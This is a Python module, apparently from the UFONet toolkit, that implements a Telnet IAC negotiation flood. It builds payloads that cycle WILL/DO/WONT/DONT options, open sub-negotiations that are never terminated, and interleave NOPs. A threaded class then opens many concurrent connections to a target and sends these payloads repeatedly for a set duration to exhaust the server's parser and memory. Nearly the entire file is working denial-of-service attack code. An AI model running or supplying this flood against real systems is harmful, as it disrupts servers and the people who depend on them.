#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Native Telnet IAC negotiation flood module for UFONet.

Telnet option negotiation is a state machine: every IAC byte pushes the
server's parser into a new state, and a sub-negotiation (SB) that never
terminates with SE keeps the parser allocating memory.  This module drives
that state machine hard: WILL/DO option cycling, unterminated SB blocks,
NOP interleaving and a combined payload.

This is a self-contained native implementation.  It has no external binary,
bridge, or framework dependency.

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

This file is part of UFONet and is distributed under the GNU General Public
License version 3 or later.
"""
from __future__ import annotations

import random
import socket
import threading
from typing import Optional, Tuple

from core.mods._attack_common import (
    MAX_CONCURRENCY,
    MAX_DURATION,
    AttackError,
    AttackStats,
    SocketRegistry,
    bounded_float,
    bounded_int,
    close_socket,
    effective_concurrency,
    format_rate,
    parse_host_port,
    resolve_addresses,
    run_bounded_workers,
)

IAC = 255
WILL = 251
WONT = 252
DO = 253
DONT = 254
SB = 250
SE = 240
NOP = 241

ECHO = 1
SGA = 3
STATUS = 5
TIMING_MARK = 6
TERMINAL_TYPE = 24
NAWS = 31
TERMINAL_SPEED = 32
LINEMODE = 34
X_DISPLAY = 35
ENVIRON = 36
AUTHENTICATION = 37
ENCRYPT = 38
NEW_ENVIRON = 39
BINARY = 0

# Options that are cheap to negotiate but expensive to process.
NEGOTIABLE_OPTIONS: Tuple[int, ...] = (
    ECHO,
    SGA,
    STATUS,
    TIMING_MARK,
    TERMINAL_TYPE,
    NAWS,
    TERMINAL_SPEED,
    LINEMODE,
    X_DISPLAY,
    ENVIRON,
    AUTHENTICATION,
    ENCRYPT,
    NEW_ENVIRON,
    BINARY,
)

MODES = ("storm", "sb", "nop", "combined")


def build_will_do_storm() -> bytes:
    """Cycle WILL/DO/WONT/DONT for every option in both directions."""
    buffer = bytearray()
    for option in NEGOTIABLE_OPTIONS:
        buffer += bytes([IAC, WILL, option])
        buffer += bytes([IAC, DO, option])
        buffer += bytes([IAC, WONT, option])
        buffer += bytes([IAC, DONT, option])
        buffer += bytes([IAC, WILL, option])
        buffer += bytes([IAC, DO, option])
    return bytes(buffer)


def build_sb_bomb() -> bytes:
    """Open sub-negotiations that never reach their SE terminator."""
    buffer = bytearray()
    # A sub-negotiation that opens and never closes.
    buffer += bytes([IAC, SB, TERMINAL_TYPE, 0])
    # Nested IAC bytes inside the sub-negotiation confuse the parser.
    buffer += bytes([IAC, IAC])
    buffer += bytes([IAC, SB, NEW_ENVIRON, 0])
    # A second sub-negotiation opened and never terminated.
    buffer += bytes([IAC, SB, NAWS])
    for option in (TERMINAL_TYPE, ENVIRON, NAWS):
        buffer += bytes([IAC, SB, option, 1])
        # A lone IAC at the end of the payload: the parser waits for a
        # command byte that never arrives.
        buffer += bytes([IAC])
    return bytes(buffer)


def build_nop_interleave() -> bytes:
    """Interleave NOPs with option negotiation to keep the parser busy."""
    buffer = bytearray()
    for _ in range(64):
        buffer += bytes([IAC, NOP])
    for option in NEGOTIABLE_OPTIONS:
        buffer += bytes([IAC, NOP, IAC, WILL, option, IAC, NOP, IAC, DO, option])
    return bytes(buffer)


def build_combined_payload() -> bytes:
    """Mix every technique in a single write."""
    buffer = bytearray()
    for option in NEGOTIABLE_OPTIONS:
        buffer += bytes([
            IAC, WILL, option,
            IAC, WONT, option,
            IAC, DO, option,
            IAC, DONT, option,
        ])
    buffer += build_sb_bomb()
    buffer += build_nop_interleave()
    return bytes(buffer)


def build_payload(mode: str) -> bytes:
    """Build the negotiation payload for one attack mode."""
    selected = str(mode or "combined").strip().lower()
    if selected not in MODES:
        raise AttackError(
            "mode must be one of %s" % ", ".join(MODES)
        )
    if selected == "storm":
        return build_will_do_storm()
    if selected == "sb":
        return build_sb_bomb()
    if selected == "nop":
        return build_nop_interleave()
    return build_combined_payload()


class TELNETIAC(object):
    """Telnet IAC negotiation flood."""

    def __init__(
        self,
        concurrency: int = 32,
        timeout: float = 10.0,
        mode: str = "combined",
        port: int = 23,
        allow_private: bool = False,
    ) -> None:
        self.concurrency = effective_concurrency(
            bounded_int(concurrency, "concurrency", 1, MAX_CONCURRENCY)
        )
        self.timeout = bounded_float(timeout, "timeout", 0.1, 60.0)
        self.mode = str(mode or "combined").strip().lower()
        if self.mode not in MODES:
            raise AttackError("mode must be one of %s" % ", ".join(MODES))
        self.port = bounded_int(port, "port", 1, 65535)
        self.allow_private = bool(allow_private)

    def _worker(
        self,
        worker_id: int,
        stop_event: threading.Event,
        stats: AttackStats,
        address: Tuple[int, str],
        payload: bytes,
        socket_registry: SocketRegistry,
    ) -> None:
        family, host = address
        sock: Optional[socket.socket] = None
        try:
            while not stop_event.is_set():
                try:
                    if sock is None:
                        sock = socket.socket(family, socket.SOCK_STREAM)
                        sock.settimeout(self.timeout)
                        sock.connect((host, self.port))
                        socket_registry.register(sock)
                    sock.sendall(payload)
                    stats.increment("bytes", len(payload))
                    stats.increment("writes")
                except Exception:
                    stats.increment("errors")
                    if sock is not None:
                        socket_registry.unregister(sock)
                        close_socket(sock)
                        sock = None
                    stop_event.wait(0.05)
        finally:
            if sock is not None:
                socket_registry.unregister(sock)
                close_socket(sock)

    def attacking(self, target: str, duration: int) -> bool:
        """Run the negotiation flood for a bounded number of seconds."""
        run_seconds = bounded_int(duration, "duration", 1, MAX_DURATION)
        host, target_port = parse_host_port(target, self.port)
        port = target_port
        addresses = resolve_addresses(
            host,
            port,
            allow_private=self.allow_private,
        )
        payload = build_payload(self.mode)

        print(
            "[Info] [AI] [TELNETIAC] Ready: %s:%d (%ds, %d workers, mode=%s)"
            % (
                host,
                port,
                run_seconds,
                self.concurrency,
                self.mode,
            )
        )

        socket_registry = SocketRegistry()
        chosen = random.choice(addresses)

        def worker(
            worker_id: int,
            stop_event: threading.Event,
            stats: AttackStats,
        ) -> None:
            self._worker(
                worker_id,
                stop_event,
                stats,
                chosen,
                payload,
                socket_registry,
            )

        stats, elapsed = run_bounded_workers(
            worker,
            self.concurrency,
            run_seconds,
            name="UFONet-TELNETIAC",
            socket_registry=socket_registry,
        )
        snapshot = stats.snapshot()
        writes = snapshot.get("writes", 0)
        errors = snapshot.get("errors", 0)
        print(
            "[Info] [AI] [TELNETIAC] Complete: writes=%d bytes=%d errors=%d "
            "rate=%.0f writes/s"
            % (
                writes,
                snapshot.get("bytes", 0),
                errors,
                format_rate(writes, elapsed),
            )
        )
        return True


__all__ = [
    "TELNETIAC",
    "build_combined_payload",
    "build_nop_interleave",
    "build_payload",
    "build_sb_bomb",
    "build_will_do_storm",
]
